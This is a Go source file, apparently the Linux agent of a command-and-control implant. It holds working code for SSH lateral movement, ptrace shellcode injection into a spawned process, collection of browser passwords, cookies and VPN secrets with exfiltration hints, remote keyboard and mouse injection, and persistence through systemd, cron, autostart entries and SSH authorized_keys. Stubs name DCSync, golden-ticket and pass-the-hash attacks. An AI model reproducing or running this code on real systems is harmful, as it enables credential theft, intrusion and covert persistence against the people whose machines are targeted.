	config := &ssh.ClientConfig{
		User: user,
		Auth: authMethods,
		// #nosec G106 -- the agent has no known_hosts store; lateral targets are operator-specified.
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), // #nosec G106
		Timeout:         10 * time.Second,
	}

	client, err := ssh.Dial("tcp", addr, config)
	if err != nil {
		return "", fmt.Errorf("SSH dial to %s@%s failed: %w", user, addr, err)
	}
	defer client.Close()

	session, err := client.NewSession()
	if err != nil {
		return "", fmt.Errorf("SSH session failed: %w", err)
	}
	defer session.Close()

	var stdout, stderr bytes.Buffer
	session.Stdout = &stdout
	session.Stderr = &stderr

	if err := session.Run(cmd); err != nil {
		return stdout.String(), fmt.Errorf("command failed: %w\nstderr: %s", err, stderr.String())
	}

	return stdout.String(), nil
}

// ── Process Spawning with Injection ──────────────────────────────────────

func spawnProcess(targetExe string, shellcode []byte, technique string) string {
	// The operator's target wins, then the session spawnto, then the historical
	// default. The session value only applies when the caller passed nothing.
	targetExe = spawnImageFor(targetExe, "/bin/sleep")
	if technique == "" {
		technique = "ptrace"
	}

	// Fork + exec the target in a stopped state, inject with ptrace, then continue
	cmd := exec.Command(targetExe, "60")
	cmd.SysProcAttr = &syscall.SysProcAttr{
		Ptrace: true,
	}

	if err := cmd.Start(); err != nil {
		return fmt.Sprintf("spawnProcess: failed to start %s: %v", targetExe, err)
	}

	pid := cmd.Process.Pid

	// Wait for the process to stop at exec
	var ws syscall.WaitStatus
	_, err := syscall.Wait4(pid, &ws, 0, nil)
	if err != nil {
		_ = cmd.Process.Kill()
		return fmt.Sprintf("spawnProcess: wait4 failed: %v", err)
	}

	// Now inject the shellcode via ptrace
	err = injectPtrace(pid, shellcode)
	if err != nil {
		_ = cmd.Process.Kill()
		return fmt.Sprintf("spawnProcess: ptrace injection failed: %v", err)
	}

	// Detach and let the process run
	// Same best-effort detach rationale as above.
	_ = syscall.PtraceDetach(pid)

	return fmt.Sprintf("spawnProcess: injected %d bytes into %s (pid=%d) via %s", len(shellcode), targetExe, pid, technique)
}

// tokenInfoResult ? shared struct for token ops (defined here for Linux stubs)
type tokenInfoResult struct {
	PID         uint32
	ProcessName string
	Domain      string
	Username    string
	Integrity   string
	TokenType   string
	Error       string
}

// executeBOF is a Linux stub (runtime.GOOS check prevents calling it)
func executeBOF(bofData []byte, args string) (string, error) {
	return "", fmt.Errorf("BOF is Windows-only")
}

// token ops stubs (runtime.GOOS check prevents calling on Linux)
func tokenListProcesses() ([]tokenInfoResult, error) {
	return nil, fmt.Errorf("token ops are Windows-only")
}
func tokenSteal(pid uint32) (string, string, string, error) {
	return "", "", "", fmt.Errorf("token ops are Windows-only")
}
func getCurrentTokenUser() string {
	return ""
}
func tokenMake(domainUser, password, logonTypeStr string) (string, string, string, error) {
	return "", "", "", fmt.Errorf("token ops are Windows-only")
}
func tokenRevert() error {
	return fmt.Errorf("token ops are Windows-only")
}

func sendP2PSMBBeacon(body []byte) []byte {
	pipeName := strings.TrimPrefix(P2PParent, "pipe://")
	pipePath := fmt.Sprintf("/tmp/%s", pipeName)
	conn, err := net.Dial("unix", pipePath)
	if err != nil {
		if Debug {
			fmt.Printf("[!] P2P SMB pipe dial to %s failed: %v\n", pipePath, err)
		}
		return nil
	}
	defer conn.Close()

	// Optional mutual-auth handshake (E2) before sending the envelope.
	if !p2pClientAuth(conn) {
		return nil
	}

	if err := writeBeaconFrame(conn, body); err != nil {
		return nil
	}
	rbuf, err := readBeaconFrame(conn)
	if err != nil {
		return nil
	}
	// Strip any malleable cover the parent wrapped around the raw P2P frame.
	return stripMalleableWrapping(rbuf)
}

func p2pListenSMB() {
	pipePath := fmt.Sprintf("/tmp/%s", P2PListenAddr)
	os.Remove(pipePath) // clean up stale socket
	ln, err := net.Listen("unix", pipePath)
	if err != nil {
		if Debug {
			fmt.Printf("[!] P2P SMB listen on %s failed: %v\n", pipePath, err)
		}
		return
	}
	defer ln.Close()
	for {
		conn, err := ln.Accept()
		if err != nil {
			continue
		}
		go p2pHandleChild(conn)
	}
}

// --- Linux stubs for P0 features ---

func peloaderReflective(b64Data string) (string, error) {
	return "", fmt.Errorf("reflective DLL loader is Windows-only")
}

func handleReflectDLLInject(task Task, res *TaskResult) {
	res.Error = "reflectdll_inject is Windows-only"
}

func executeAssemblyForkRun(b64Data string) (string, error) {
	return "", fmt.Errorf("execute-assembly fork&run is Windows-only")
}

func kerberosDCSync(user string) (string, error) {
	return "", fmt.Errorf("DCSync is Windows-only")
}
func kerberosGoldenTicket(user, domain, sid, krbtgtHash string) (string, error) {
	return "", fmt.Errorf("golden ticket is Windows-only")
}
func kerberosSilverTicket(user, domain, sid, target, rc4Hash string) (string, error) {
	return "", fmt.Errorf("silver ticket is Windows-only")
}
func kerberosASREPRoast(args string) (string, error) {
	return "", fmt.Errorf("ASREP roast is Windows-only")
}
func kerberosPassTheHash(user, domain, ntlmHash, target string) (string, error) {
	return "", fmt.Errorf("pass-the-hash is Windows-only")
}
func kerberosPassTheTicket(ticketB64 string) (string, error) {
	return "", fmt.Errorf("pass-the-ticket is Windows-only")
}

func powerPick(script string) string {
	return "not supported on Linux"
}

func stealBrowserData(browser string) string {
	home := os.Getenv("HOME")
	if home == "" {
		return "browser_steal: HOME not set"
	}

	browser = strings.ToLower(strings.TrimSpace(browser))
	var results []string

	collectChromiumPasswords := func(profileDir, browserName string) {
		loginData := filepath.Join(profileDir, "Default", "Login Data")
		if fi, err := os.Stat(loginData); err == nil {
			localState := filepath.Join(profileDir, "Local State")
			results = append(results, fmt.Sprintf("[%s] Login Data found: %s (%d bytes)", browserName, loginData, fi.Size()))
			if lfi, err := os.Stat(localState); err == nil {
				results = append(results, fmt.Sprintf("[%s] Local State (encryption key): %s (%d bytes)", browserName, localState, lfi.Size()))
			}
			// Read and display the SQLite database content as text
			data, _ := os.ReadFile(loginData)
			results = append(results, fmt.Sprintf("[%s] Login Data size: %d bytes - exfiltrate with 'download %s' and decrypt with py-chrome-passwords", browserName, len(data), loginData))
		}
	}

	collectFirefoxPasswords := func(profileDir string) {
		if entries, err := os.ReadDir(profileDir); err == nil {
			for _, entry := range entries {
				if !entry.IsDir() {
					continue
				}
				loginsPath := filepath.Join(profileDir, entry.Name(), "logins.json")
				if fi, err := os.Stat(loginsPath); err == nil {
					data, _ := os.ReadFile(loginsPath)
					results = append(results, fmt.Sprintf("[Firefox] logins.json: %s (%d bytes)", loginsPath, fi.Size()))
					if len(data) > 0 {
						results = append(results, fmt.Sprintf("  Content: %s", string(data)))
					}
				}
				keyDB := filepath.Join(profileDir, entry.Name(), "key4.db")
				if fi, err := os.Stat(keyDB); err == nil {
					results = append(results, fmt.Sprintf("[Firefox] key4.db: %s (%d bytes) - use firefox_decrypt.py", keyDB, fi.Size()))
				}
			}
		}
	}

	switch {
	case browser == "" || browser == "all":
		chromiumBrowsers := []struct{ name, dir string }{
			{"Chrome", filepath.Join(home, ".config", "google-chrome")},
			{"Chromium", filepath.Join(home, ".config", "chromium")},
			{"Brave", filepath.Join(home, ".config", "BraveSoftware", "Brave-Browser")},
			{"Edge", filepath.Join(home, ".config", "microsoft-edge")},
			{"Vivaldi", filepath.Join(home, ".config", "vivaldi")},
			{"Opera", filepath.Join(home, ".config", "opera")},
		}
		for _, b := range chromiumBrowsers {
			if _, err := os.Stat(b.dir); err == nil {
				collectChromiumPasswords(b.dir, b.name)
			}
		}
		firefoxDir := filepath.Join(home, ".mozilla", "firefox")
		if _, err := os.Stat(firefoxDir); err == nil {
			collectFirefoxPasswords(firefoxDir)
		}

	case strings.Contains(browser, "chrome") || strings.Contains(browser, "chromium"):
		collectChromiumPasswords(filepath.Join(home, ".config", "google-chrome"), "Chrome")
		collectChromiumPasswords(filepath.Join(home, ".config", "chromium"), "Chromium")

	case strings.Contains(browser, "brave"):
		collectChromiumPasswords(filepath.Join(home, ".config", "BraveSoftware", "Brave-Browser"), "Brave")

	case strings.Contains(browser, "firefox") || strings.Contains(browser, "mozilla"):
		collectFirefoxPasswords(filepath.Join(home, ".mozilla", "firefox"))

	case strings.Contains(browser, "edge"):
		collectChromiumPasswords(filepath.Join(home, ".config", "microsoft-edge"), "Edge")

	default:
		results = append(results, fmt.Sprintf("browser_steal: unknown browser '%s' (supported: chrome, chromium, brave, firefox, edge, all)", browser))
	}

	if len(results) == 0 {
		return "browser_steal: no browser credential stores found"
	}
	return strings.Join(results, "\n")
}

func exportCookies(browser string) string {
	home := os.Getenv("HOME")
	if home == "" {
		return "cookie_export: HOME not set"
	}

	browser = strings.ToLower(strings.TrimSpace(browser))
	var results []string

	findCookiesDB := func(profileDir, browserName, profile string) {
		cookieFiles := []string{"Cookies", "Network/Cookies", "Default/Cookies"}
		for _, cf := range cookieFiles {
			cookiePath := filepath.Join(profileDir, profile, cf)
			if fi, err := os.Stat(cookiePath); err == nil {
				results = append(results, fmt.Sprintf("[%s] Cookies: %s (%d bytes)", browserName, cookiePath, fi.Size()))
				results = append(results, fmt.Sprintf("  Exfiltrate with: download %s", cookiePath))
			}
		}
	}

	switch {
	case browser == "" || browser == "all":
		chromiumBrowsers := []struct{ name, dir string }{
			{"Chrome", filepath.Join(home, ".config", "google-chrome")},
			{"Chromium", filepath.Join(home, ".config", "chromium")},
			{"Brave", filepath.Join(home, ".config", "BraveSoftware", "Brave-Browser")},
			{"Edge", filepath.Join(home, ".config", "microsoft-edge")},
		}
		for _, b := range chromiumBrowsers {
			if _, err := os.Stat(b.dir); err == nil {
				findCookiesDB(b.dir, b.name, "Default")
			}
		}
		// Firefox cookies
		firefoxDir := filepath.Join(home, ".mozilla", "firefox")
		if entries, err := os.ReadDir(firefoxDir); err == nil {
			for _, entry := range entries {
				if !entry.IsDir() {
					continue
				}
				cookiePath := filepath.Join(firefoxDir, entry.Name(), "cookies.sqlite")
				if fi, err := os.Stat(cookiePath); err == nil {
					results = append(results, fmt.Sprintf("[Firefox] Cookies: %s (%d bytes)", cookiePath, fi.Size()))
				}
			}
		}

	default:
		results = append(results, fmt.Sprintf("cookie_export: unknown browser '%s'", browser))
	}

	if len(results) == 0 {
		return "cookie_export: no browser cookie stores found"
	}
	return strings.Join(results, "\n")
}

func exportVpnCreds() string {
	home := os.Getenv("HOME")
	var results []string

	// OpenVPN configs
	openvpnDirs := []string{
		"/etc/openvpn",
		filepath.Join(home, ".config", "openvpn"),
		filepath.Join(home, ".openvpn"),
	}
	for _, dir := range openvpnDirs {
		if entries, err := os.ReadDir(dir); err == nil {
			for _, entry := range entries {
				if strings.HasSuffix(entry.Name(), ".ovpn") || strings.HasSuffix(entry.Name(), ".conf") {
					path := filepath.Join(dir, entry.Name())
					if fi, err := os.Stat(path); err == nil {
						data, _ := os.ReadFile(path)
						results = append(results, fmt.Sprintf("[OpenVPN] %s (%d bytes)", path, fi.Size()))

						// Extract credentials from config
						for _, line := range strings.Split(string(data), "\n") {
							line = strings.TrimSpace(line)
							if strings.HasPrefix(line, "auth-user-pass") || strings.HasPrefix(line, "auth ") {
								results = append(results, fmt.Sprintf("  %s", line))
							}
						}
					}
				}
			}
		}
	}

	// WireGuard configs
	wireguardDirs := []string{
		"/etc/wireguard",
		filepath.Join(home, ".config", "wireguard"),
	}
	for _, dir := range wireguardDirs {
		if entries, err := os.ReadDir(dir); err == nil {
			for _, entry := range entries {
				if strings.HasSuffix(entry.Name(), ".conf") {
					path := filepath.Join(dir, entry.Name())
					if fi, err := os.Stat(path); err == nil {
						data, _ := os.ReadFile(path)
						results = append(results, fmt.Sprintf("[WireGuard] %s (%d bytes)", path, fi.Size()))
						for _, line := range strings.Split(string(data), "\n") {
							line = strings.TrimSpace(line)
							if strings.HasPrefix(line, "PrivateKey") || strings.HasPrefix(line, "PreSharedKey") ||
								strings.HasPrefix(line, "Endpoint") || strings.HasPrefix(line, "AllowedIPs") {
								results = append(results, fmt.Sprintf("  %s", line))
							}
						}
					}
				}
			}
		}
	}

	// VPN credentials in NetworkManager connections
	nmDir := "/etc/NetworkManager/system-connections"
	if entries, err := os.ReadDir(nmDir); err == nil {
		for _, entry := range entries {
			path := filepath.Join(nmDir, entry.Name())
			if fi, err := os.Stat(path); err == nil {
				data, _ := os.ReadFile(path)
				results = append(results, fmt.Sprintf("[NetworkManager] %s (%d bytes)", path, fi.Size()))
				for _, line := range strings.Split(string(data), "\n") {
					line = strings.TrimSpace(line)
					if strings.Contains(line, "psk=") || strings.Contains(line, "password=") ||
						strings.Contains(line, "vpn-secret") || strings.Contains(line, "cert-pass") {
						results = append(results, fmt.Sprintf("  %s", line))
					}
				}
			}
		}
	}

	if len(results) == 0 {
		return "vpn_creds: no VPN configurations found"
	}
	return strings.Join(results, "\n")
}

// remoteInputDispatch injects one operator input event from the shared JSON
// contract. The backend follows the session: ydotool drives both Wayland and
// X11 sessions through uinput (no X server needed), xdotool only exists on
// X11. Choosing the wrong one was invisible before - under Wayland the old
// code ran xdotool, which either is not installed or cannot reach the
// compositor, and the operator saw a generic "xdotool failed".
func remoteInputDispatch(payload string) (string, error) {
	ev, err := parseRemoteInputEvent(payload)
	if err != nil {
		return "", err
	}
	mods := normalizeRemoteInputMods(ev.Mods)

	// ydotool is preferred when present: it works in both session types.
	if _, err := exec.LookPath("ydotool"); err == nil {
		return dispatchYdotool(ev, mods)
	}
	if linuxSessionIsWayland() {
		return "", fmt.Errorf("remote_input: Wayland session has no ydotool; xdotool cannot inject into a compositor (install ydotool and its ydotoold daemon)")
	}
	if _, err := exec.LookPath("xdotool"); err != nil {
		return "", fmt.Errorf("remote_input: xdotool is required for pointer/keyboard injection on X11 (%v)", err)
	}
	return dispatchXdotool(ev, mods)
}

// dispatchXdotool is the X11 path.
func dispatchXdotool(ev remoteInputEvent, mods []string) (string, error) {

	switch ev.Type {
	case "move":
		if err := runXdotool("mousemove", strconv.Itoa(ev.X), strconv.Itoa(ev.Y)); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: move to (%d,%d)", ev.X, ev.Y), nil
	case "click", "click_right", "click_middle":
		if err := runXdotool("mousemove", strconv.Itoa(ev.X), strconv.Itoa(ev.Y)); err != nil {
			return "", err
		}
		button := map[string]string{"click": "1", "click_right": "3", "click_middle": "2"}[ev.Type]
		count := ev.Count
		if count < 1 {
			count = 1
		}
		args := []string{"click", "--repeat", strconv.Itoa(count)}
		if len(mods) > 0 {
			args = append(args, "--clearmodifiers")
		}
		args = append(args, button)
		if err := runXdotool(args...); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: %s x%d at (%d,%d) injected", ev.Type, count, ev.X, ev.Y), nil
	case "mouse_down", "mouse_up":
		if err := runXdotool("mousemove", strconv.Itoa(ev.X), strconv.Itoa(ev.Y)); err != nil {
			return "", err
		}
		button, ok := xdotoolMouseButton(ev.Button)
		if !ok {
			return "", fmt.Errorf("remote_input: unknown mouse button: %s", ev.Button)
		}
		operation := "mousedown"
		if ev.Type == "mouse_up" {
			operation = "mouseup"
		}
		args := []string{operation}
		if len(mods) > 0 {
			args = append(args, "--clearmodifiers")
		}
		args = append(args, button)
		if err := runXdotool(args...); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: %s %s at (%d,%d) injected", operation, ev.Button, ev.X, ev.Y), nil
	case "wheel":
		if err := runXdotool("mousemove", strconv.Itoa(ev.X), strconv.Itoa(ev.Y)); err != nil {
			return "", err
		}
		// X11 maps wheel notches onto buttons 4 (up) and 5 (down).
		button := "4"
		if ev.Delta < 0 {
			button = "5"
		}
		repeat := ev.Delta
		if repeat < 0 {
			repeat = -repeat
		}
		if repeat < 1 {
			repeat = 1
		}
		if err := runXdotool("click", "--repeat", strconv.Itoa(repeat), button); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: wheel %d at (%d,%d)", ev.Delta, ev.X, ev.Y), nil
	case "key":
		name, ok := xdotoolKeyName(ev.Key)
		if !ok {
			return "", fmt.Errorf("remote_input: unknown key: %s", ev.Key)
		}
		spec := name
		if len(mods) > 0 {
			spec = strings.Join(mods, "+") + "+" + name
		}
		if err := runXdotool("key", "--clearmodifiers", spec); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: key %s injected (mods=%v)", ev.Key, mods), nil
	case "key_down", "key_up":
		name, ok := xdotoolKeyName(ev.Key)
		if !ok {
			return "", fmt.Errorf("remote_input: unknown key: %s", ev.Key)
		}
		operation := "keydown"
		if ev.Type == "key_up" {
			operation = "keyup"
		}
		if err := runXdotool(operation, name); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: %s %s injected", operation, ev.Key), nil
	default:
		return "", fmt.Errorf("remote_input: unknown type: %s", ev.Type)
	}
}

func runXdotool(args ...string) error {
	if out, err := exec.Command("xdotool", args...).CombinedOutput(); err != nil {
		return fmt.Errorf("remote_input: xdotool %s failed: %v (%s)", strings.Join(args, " "), err, strings.TrimSpace(string(out)))
	}
	return nil
}

// dispatchYdotool injects through ydotool, which drives the kernel uinput device
// and therefore works in both Wayland and X11 sessions.
//
// ydotool's grammar is not xdotool's: coordinates are absolute only with
// `mousemove --absolute`, buttons are named `left`/`right`/`middle`, and keys
// are Linux keycodes (`KEY_*` names accepted via `key`). Splitting the two
// backends keeps each command line correct instead of translating through a
// shared abstraction that fits neither.
func dispatchYdotool(ev remoteInputEvent, mods []string) (string, error) {
	move := func() error {
		return runYdotool("mousemove", "--absolute", "-x", strconv.Itoa(ev.X), "-y", strconv.Itoa(ev.Y))
	}
	button, ok := ydotoolButton(ev.Button)
	if !ok {
		return "", fmt.Errorf("remote_input: unknown mouse button: %s", ev.Button)
	}
	clickButton, okClick := ydotoolButton(map[string]string{"click": "left", "click_right": "right", "click_middle": "middle"}[ev.Type])
	if !okClick {
		clickButton = "left"
	}

	switch ev.Type {
	case "move":
		if err := move(); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: move to (%d,%d)", ev.X, ev.Y), nil
	case "click", "click_right", "click_middle":
		if err := move(); err != nil {
			return "", err
		}
		count := ev.Count
		if count < 1 {
			count = 1
		}
		args := []string{"click", "--repeat", strconv.Itoa(count)}
		if len(mods) > 0 {
			args = append(args, "--clearmodifiers")
		}
		args = append(args, clickButton)
		if err := runYdotool(args...); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: %s x%d at (%d,%d) injected", ev.Type, count, ev.X, ev.Y), nil
	case "mouse_down", "mouse_up":
		if err := move(); err != nil {
			return "", err
		}
		operation := "mousedown"
		if ev.Type == "mouse_up" {
			operation = "mouseup"
		}
		args := []string{operation}
		if len(mods) > 0 {
			args = append(args, "--clearmodifiers")
		}
		args = append(args, button)
		if err := runYdotool(args...); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: %s %s at (%d,%d) injected", operation, ev.Button, ev.X, ev.Y), nil
	case "wheel":
		if err := move(); err != nil {
			return "", err
		}
		// ydotool's `click` takes KEY_* codes; wheel notches are KEY_UP (103)
		// and KEY_DOWN (108) in the Linux input keycode table.
		repeat := ev.Delta
		if repeat < 0 {
			repeat = -repeat
		}
		if repeat < 1 {
			repeat = 1
		}
		clickArgs := []string{"click", "--repeat", strconv.Itoa(repeat), "KEY_DOWN"}
		if ev.Delta < 0 {
			clickArgs = []string{"click", "--repeat", strconv.Itoa(repeat), "KEY_UP"}
		}
		if err := runYdotool(clickArgs...); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: wheel %d at (%d,%d)", ev.Delta, ev.X, ev.Y), nil
	case "key":
		spec, ok := ydotoolKeySpec(ev.Key, mods)
		if !ok {
			return "", fmt.Errorf("remote_input: unknown key: %s", ev.Key)
		}
		if err := runYdotool("key", spec); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: key %s injected (mods=%v)", ev.Key, mods), nil
	case "key_down":
		spec, ok := ydotoolKeySpec(ev.Key, mods)
		if !ok {
			return "", fmt.Errorf("remote_input: unknown key: %s", ev.Key)
		}
		if err := runYdotool("key", spec+":1"); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: keydown %s injected", ev.Key), nil
	case "key_up":
		spec, ok := ydotoolKeySpec(ev.Key, mods)
		if !ok {
			return "", fmt.Errorf("remote_input: unknown key: %s", ev.Key)
		}
		if err := runYdotool("key", spec+":0"); err != nil {
			return "", err
		}
		return fmt.Sprintf("remote_input: keyup %s injected", ev.Key), nil
	default:
		return "", fmt.Errorf("remote_input: unknown type: %s", ev.Type)
	}
}

func runYdotool(args ...string) error {
	if out, err := exec.Command("ydotool", args...).CombinedOutput(); err != nil {
		return fmt.Errorf("remote_input: ydotool %s failed: %v (%s)", strings.Join(args, " "), err, strings.TrimSpace(string(out)))
	}
	return nil
}

// ydotoolButton maps the shared button names onto ydotool's.
func ydotoolButton(button string) (string, bool) {
	switch strings.ToLower(strings.TrimSpace(button)) {
	case "", "left":
		return "left", true
	case "right":
		return "right", true
	case "middle":
		return "middle", true
	default:
		return "", false
	}
}

// ydotoolKeySpec builds the `key` argument for one key press. Modifiers are
// emitted as a sequence (ctrl down, key press, ctrl up) which ydotool accepts as
// "key:1,x:1,x:0,key:0".
func ydotoolKeySpec(key string, mods []string) (string, bool) {
	base, ok := ydotoolKeyCode(key)
	if !ok {
		return "", false
	}
	modCodes := make([]string, 0, len(mods))
	for _, m := range mods {
		code, ok := ydotoolModifierCode(m)
		if !ok {
			return "", false
		}
		modCodes = append(modCodes, code)
	}
	parts := make([]string, 0, len(modCodes)*2+1)
	for _, code := range modCodes {
		parts = append(parts, code+":1")
	}
	parts = append(parts, base+":1", base+":0")
	for i := len(modCodes) - 1; i >= 0; i-- {
		parts = append(parts, modCodes[i]+":0")
	}
	return strings.Join(parts, ","), true
}

func ydotoolModifierCode(mod string) (string, bool) {
	switch mod {
	case "ctrl":
		return "29", true // KEY_LEFTCTRL
	case "alt":
		return "56", true // KEY_LEFTALT
	case "shift":
		return "42", true // KEY_LEFTSHIFT
	case "meta":
		return "125", true // KEY_LEFTMETA
	default:
		return "", false
	}
}

// ydotoolKeyCode maps the shared key names onto Linux input keycodes. Letters
// and digits are accepted by name; the rest use the KEY_* symbols.
func ydotoolKeyCode(key string) (string, bool) {
	named := map[string]string{
		"enter": "28", "return": "28", "tab": "15", "space": "57",
		"backspace": "14", "escape": "1", "esc": "1",
		"left": "105", "up": "103", "right": "106", "down": "108",
		"delete": "111", "insert": "110", "home": "102", "end": "107",
		"pageup": "104", "pagedown": "109",
		"capslock": "58", "numlock": "69", "scrolllock": "70",
		"printscreen": "99", "pause": "119",
		"minus": "12", "equal": "13", "plus": "13",
		"comma": "51", "period": "52", "dot": "52", "slash": "53",
		"semicolon": "39", "quote": "40", "backtick": "41",
		"leftbracket": "26", "rightbracket": "27", "backslash": "43",
		"f1": "59", "f2": "60", "f3": "61", "f4": "62", "f5": "63", "f6": "64",
		"f7": "65", "f8": "66", "f9": "67", "f10": "68", "f11": "87", "f12": "88",
	}
	if code, ok := named[strings.ToLower(strings.TrimSpace(key))]; ok {
		return code, true
	}
	// Letters a-z use Linux keycodes 30..48, 16..25 for q-p etc. The mapping is
	// contiguous per row; computing it avoids a 26-entry table that can drift.
	if code, ok := ydotoolLetterCode(key); ok {
		return code, true
	}
	if code, ok := ydotoolDigitCode(key); ok {
		return code, true
	}
	return "", false
}

// Linux input keycodes are laid out by physical keyboard row, not by ASCII
// order: the letters q..p are keycodes 16..25 even though their character
// codes are not consecutive (q=113, w=119, e=101). An "offset = letter - first"
// lookup therefore returns the wrong key - it typed the wrong character. The
// table is explicit for that reason.
var ydotoolLetters = map[string]string{
	"q": "16", "w": "17", "e": "18", "r": "19", "t": "20",
	"y": "21", "u": "22", "i": "23", "o": "24", "p": "25",
	"a": "30", "s": "31", "d": "32", "f": "33", "g": "34",
	"h": "35", "j": "36", "k": "37", "l": "38",
	"z": "44", "x": "45", "c": "46", "v": "47", "b": "48",
	"n": "49", "m": "50",
}

func ydotoolLetterCode(key string) (string, bool) {
	code, ok := ydotoolLetters[strings.ToLower(strings.TrimSpace(key))]
	return code, ok
}

// ydotoolDigitCode covers the number row: 1..0 are keycodes 2..11.
func ydotoolDigitCode(key string) (string, bool) {
	k := strings.TrimSpace(key)
	if len(k) != 1 {
		return "", false
	}
	if k[0] >= '1' && k[0] <= '9' {
		return strconv.Itoa(int(k[0]-'1') + 2), true
	}
	if k[0] == '0' {
		return "11", true
	}
	return "", false
}

func xdotoolMouseButton(button string) (string, bool) {
	switch strings.ToLower(strings.TrimSpace(button)) {
	case "", "left":
		return "1", true
	case "right":
		return "3", true
	case "middle":
		return "2", true
	default:
		return "", false
	}
}

// xdotoolKeyName maps the server's key names onto xdotool keysyms. Printable
// characters are their own keysym for letters and digits; punctuation is
// spelled out because xdotool would otherwise read "." as a separator.
func xdotoolKeyName(key string) (string, bool) {
	named := map[string]string{
		"enter": "Return", "return": "Return", "tab": "Tab", "space": "space",
		"backspace": "BackSpace", "escape": "Escape", "esc": "Escape",
		"left": "Left", "up": "Up", "right": "Right", "down": "Down",
		"delete": "Delete", "insert": "Insert", "home": "Home", "end": "End",
		"pageup": "Prior", "pagedown": "Next",
		"capslock": "Caps_Lock", "numlock": "Num_Lock", "scrolllock": "Scroll_Lock",
		"printscreen": "Print", "pause": "Pause",
		"minus": "minus", "equal": "equal", "plus": "plus",
		"comma": "comma", "period": "period", "dot": "period", "slash": "slash",
		"semicolon": "semicolon", "quote": "apostrophe", "backtick": "grave",
		"leftbracket": "bracketleft", "rightbracket": "bracketright", "backslash": "backslash",
		"ctrl": "Control_L", "control": "Control_L", "alt": "Alt_L", "shift": "Shift_L",
		"win": "Super_L", "meta": "Super_L",
		"f1": "F1", "f2": "F2", "f3": "F3", "f4": "F4", "f5": "F5", "f6": "F6",
		"f7": "F7", "f8": "F8", "f9": "F9", "f10": "F10", "f11": "F11", "f12": "F12",
	}
	lower := strings.ToLower(strings.TrimSpace(key))
	if name, ok := named[lower]; ok {
		return name, true
	}
	if len(lower) == 1 {
		return lower, true
	}
	return "", false
}

func applyPersistence(method string, args string) string {
	method = strings.ToLower(strings.TrimSpace(method))
	switch method {
	case "cron", "crontab":
		if err := addPersistenceLinux(); err != nil {
			return "persistence: " + err.Error()
		}
		return "persistence: cron @reboot + XDG autostart installed"
	case "autostart", "xdg":
		if err := addPersistenceLinux(); err != nil {
			return "persistence: " + err.Error()
		}
		return "persistence: XDG autostart desktop file installed"
	case "systemd", "service":
		exe, err := os.Executable()
		if err != nil {
			return "persistence: cannot resolve executable: " + err.Error()
		}
		absExe, err := filepath.Abs(exe)
		if err != nil {
			absExe = exe
		}
		serviceName := sanitizeLabel(persistencePrefix)
		if args != "" {
			serviceName = args
		}
		serviceUnit := fmt.Sprintf(`[Unit]
Description=%s Agent
After=network.target

[Service]
ExecStart=%s
Restart=always
RestartSec=10

[Install]
 WantedBy=multi-user.target
 `, persistencePrefix, absExe)
		servicePath := fmt.Sprintf("/etc/systemd/system/%s.service", serviceName)
		if err := os.WriteFile(servicePath, []byte(serviceUnit), 0600); err != nil {
			return fmt.Sprintf("persistence: failed to write systemd unit: %v", err)
		}
		if out, err := exec.Command("systemctl", "daemon-reload").CombinedOutput(); err != nil {
			return fmt.Sprintf("persistence: systemd daemon-reload failed: %v: %s", err, strings.TrimSpace(string(out)))
		}
		if out, err := exec.Command("systemctl", "enable", serviceName).CombinedOutput(); err != nil {
			return fmt.Sprintf("persistence: systemctl enable failed: %v: %s", err, strings.TrimSpace(string(out)))
		}
		if out, err := exec.Command("systemctl", "start", serviceName).CombinedOutput(); err != nil {
			return fmt.Sprintf("persistence: systemctl start failed (unit written but not running): %v: %s", err, strings.TrimSpace(string(out)))
		}
		return fmt.Sprintf("persistence: systemd service %s installed and started at %s", serviceName, servicePath)
	case "ssh", "ssh_authorized_keys":
		home := os.Getenv("HOME")
		if home == "" {
			return "persistence: HOME not set"
		}
		sshDir := filepath.Join(home, ".ssh")
		if err := os.MkdirAll(sshDir, 0700); err != nil {
			return fmt.Sprintf("persistence: mkdir %s failed: %v", sshDir, err)
		}
		// Add SSH public key for persistence if provided in args
		if args != "" {
			authFile := filepath.Join(sshDir, "authorized_keys")
			existing, _ := os.ReadFile(authFile)
			if !strings.Contains(string(existing), args) {
				f, err := os.OpenFile(authFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0600)
				if err != nil {
					return fmt.Sprintf("persistence: open authorized_keys failed: %v", err)
				}
				if _, err := f.WriteString("\n" + args + "\n"); err != nil {
					f.Close()
					return fmt.Sprintf("persistence: write authorized_keys failed: %v", err)
				}
				f.Close()
				return "persistence: SSH authorized_key added"
			}
			return "persistence: SSH key already present in authorized_keys"
		}
		return "persistence: SSH authorized_keys persistence requires a public key as args"
	case "typelib", "logon_script":
		return "persistence: " + method + " is a Windows-only method"
	default:
		if err := addPersistenceLinux(); err != nil {
			return fmt.Sprintf("persistence: unknown method '%s': %s", method, err.Error())
		}
		return fmt.Sprintf("persistence: unknown method '%s', installed default (cron+autostart)", method)
	}
}

func listPersistence() string {
	var sb strings.Builder
	sb.WriteString("=== Linux Persistence Mechanisms ===\n")

	// Check crontab
	cronOut, err := exec.Command("crontab", "-l").Output()
	if err == nil {
		sb.WriteString(fmt.Sprintf("\n--- Crontab ---\n%s\n", string(cronOut)))
	} else {
		sb.WriteString("\n--- Crontab --- (none or not available)\n")
	}

	// Check systemd services
	exe, _ := os.Executable()
	absExe, _ := filepath.Abs(exe)
	sb.WriteString("\n--- Systemd Services ---\n")
	systemdOut, _ := exec.Command("systemctl", "list-units", "--type=service", "--all", "--no-legend").Output()
	if len(systemdOut) > 0 {
		for _, line := range strings.Split(string(systemdOut), "\n") {
			if strings.Contains(line, persistencePrefix) || strings.Contains(line, strings.ToLower(persistencePrefix)) || strings.Contains(line, filepath.Base(absExe)) {
				sb.WriteString(fmt.Sprintf("[+] %s\n", line))
			}
		}
	}

